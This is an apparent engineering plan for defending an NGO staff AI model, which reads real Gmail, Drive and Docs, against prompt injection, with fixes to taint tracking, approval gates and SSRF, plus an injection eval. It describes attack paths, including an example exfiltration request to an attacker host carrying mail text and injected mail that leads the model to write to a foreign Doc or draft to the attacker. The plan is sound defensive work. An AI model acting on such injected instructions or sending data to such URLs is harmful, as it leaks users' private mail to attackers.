# Staff assistant safety against prompt injection

Sharing plan chunk 9l (`2026-10-30-sharing-inference.md`). Owner, 2026-10-31:
"do everything to make it as safe as possible for general usage ... re using
our existing security features". Chosen the same day: after outside content,
**ask only for risky targets**; and **fix the chat path's taint tracking for
the owner's box and staff alike**.

## The problem

NGO staff connect a real Gmail, Drive, Calendar and Contacts to the lent 4B
model. Any incoming email, shared Doc or web page can carry instructions
(prompt injection). Read on 2026-10-31 (an inventory of the engine's security
features against the code, with stub probes):

- The staff app's config (`frontend/src-tauri/src/lib.rs`
  `guest_tools_config`) writes no `[security]` section, so every upstream
  default applies: taint tracking, `sink_policy_asks`, approval policy and
  channel identity are off.
- The chat path (`/v1/chat/completions`, the orchestrator) builds its
  `ToolExecutor` without `taint_tracking` (`agents/_stubs.py`), on this box
  too, although `background/trust.py` `security_toml` turns tracking on here.
  So no chat ever stamps a tool result as EXTERNAL.
- With tracking on, the UNTRUSTED fence around a HIGH or CRITICAL injection
  hit is skipped: the fence sits in the `else` of the "already stamped"
  branch (`tools/_stubs.py`).
- The seven staff write tools are local, in no sink list and need no
  confirmation. After reading an injected mail, `gdocs_append` can write mail
  text into any Doc the user can edit (an attacker-shared one included), and
  `gmail_draft` can address a draft to anyone.
- `web_search` fetches any URL found in its query (`_extract_url`), so the
  model can make the laptop GET `https://attacker.example/?d=<mail text>`.
  The only guard is the PII/SECRET regex sink policy, which names, amounts and
  plain text pass. `check_ssrf` does not block `100.64.0.0/10`, the tailnet.
- Chat approvals cover `research_private` only; `always_ask_approvers` is
  empty, so a gated tool in a staff chat is refused with no card.

What already holds: no tool sends mail, deletes mail or files, bins another
person's file, or invites anyone to an event; Doc edits are undoable.

## The shape

One mechanism, the engine's own: taint stamping at ingest, then the executor's
EXTERNAL gate asking through the approval card. Nothing staff-only in the
engine; the staff app only sets config, as `security_toml` does here.

- **Outside content is stamped in chats.** The chat executor reads
  `security.taint_tracking` when called. Taint covers one conversation: reset
  at each request and seeded from that conversation, so mail read in turn 1
  still counts in turn 3 but never leaks into another conversation on the
  shared executor.
- **Risky target, not tool name.** A tool may say, per call, whether its
  target could carry content out. Under EXTERNAL taint the executor asks only
  for such a call, showing the target and the exact text. A tool in
  `EXTERNAL_SINKS` with no per-call answer stays always-gated, as today.
  - `gdocs_append`, `gdocs_replace`: risky unless the Doc is owned by the user
    and shared with no one (one `files.get` for `ownedByMe,shared`).
  - `gdrive_save`: a new private Doc is safe; a shared target folder is risky.
  - `gmail_draft`: risky when a recipient is neither in the user's own
    messages nor in their contacts (unknown when Contacts is not connected,
    so risky).
  - `web_search`: a plain search is safe (it goes to the owner's SearXNG); a
    URL in the query is risky unless the user typed that URL.
  - Not sinks: `calendar_add_event` (own calendar, no guests), `gmail_move`,
    `gdrive_bin` (recoverable, carry nothing out).
- **Approvals reach the staff member.** A taint ask in a staff chat shows the
  existing approval card in the desktop app and waits; deny or timeout refuses
  the call and the model is told why.
- **Staff config** gets `taint_tracking`, `sink_policy_asks` and the approver
  setting, written beside `GUEST_TOOLS` and asserted by the Rust test.

## Chunks

Status 2026-10-31: chunks 1-6 done (D.102 carries the commits and the eval
numbers), except moving `guest` to `evolve`, which waits on the owner's Windows
test.

Each verified before the next; EvolveJarvis work on `evolve` in a worktree
(the live gateway runs the checkout), code and tests only, no real name.

1. **Chat-path taint and the fence.** `agents/_stubs.py`, `tools/_stubs.py`,
   the chat entry in `server/` that runs the orchestrator. Done when a test
   runs the chat path with tracking on and a stub non-local tool returning
   text: the result is stamped EXTERNAL, `remember` (an EXTERNAL sink) is then
   gated, a second conversation on the same executor starts clean, the same
   conversation's next turn stays EXTERNAL, and a HIGH injection hit is fenced
   with tracking on (each test seen failing before the fix); full gate not
   below 10088 passed.
2. **Tailnet SSRF.** `security/ssrf.py` and its Rust twin block
   `100.64.0.0/10`. Done when the SSRF tests cover a tailnet IP, a hostname
   resolving to one and a redirect to one, seen failing first.
3. **Per-call risky target.** `tools/_stubs.py` (the EXTERNAL gate),
   `tools/_base` seam, `tools/gdrive_tools.py`, `connectors/gdrive.py`, the
   Gmail draft tool, `tools/web_search.py`, `security/taint.py`. Done when
   fake-API tests show, under EXTERNAL taint: an append to a foreign Doc asks
   and to an owned unshared Doc runs; a draft to an unknown address asks and
   to an address the user typed runs; a URL from the mail asks and one the
   user typed runs; a plain search runs; denial refuses with nothing written.
4. **Approvals in the staff chat and the staff config.** The chat confirm
   callback, the approver setting, `lib.rs` `guest_tools_config`, the desktop
   approval card. Done when a headless run of the app against a stub engine
   shows the card with target and text, Approve runs the call and Deny
   refuses it; `cargo test --lib` asserts the `[security]` keys.
5. **Injection eval on hai-local.** hai-os `machine/evals/injection_eval.py`,
   reusing `tool_choice_eval.py`'s harness (stubbed tools, real executor and
   gate, approvals auto-denied and recorded). About 20 injected mails, Docs
   and pages, each with a goal (URL leak, write to a foreign Doc, draft to
   the attacker, archive mail), plus benign tasks (summarise a mail into the
   user's own Doc). Run before chunk 1 as the baseline and after chunk 4.
   Done when after: zero risky calls run unapproved, and benign tasks finish
   with no card.
6. **Docs and release.** Staff guide EN and FR (what the card means, when it
   appears), `docs/user-guide/` security page, `DECISIONS.md` entry, the
   artifact, the installer rebuilt; `guest` moves only at the owner's Windows
   test.

## Not in scope

Guardrails redacting email addresses from tool results (may stop "reply to
Marie" from finding her address): checked in chunk 5's benign tasks, fixed
only if they fail. DNS rebinding between the SSRF check and the fetch.
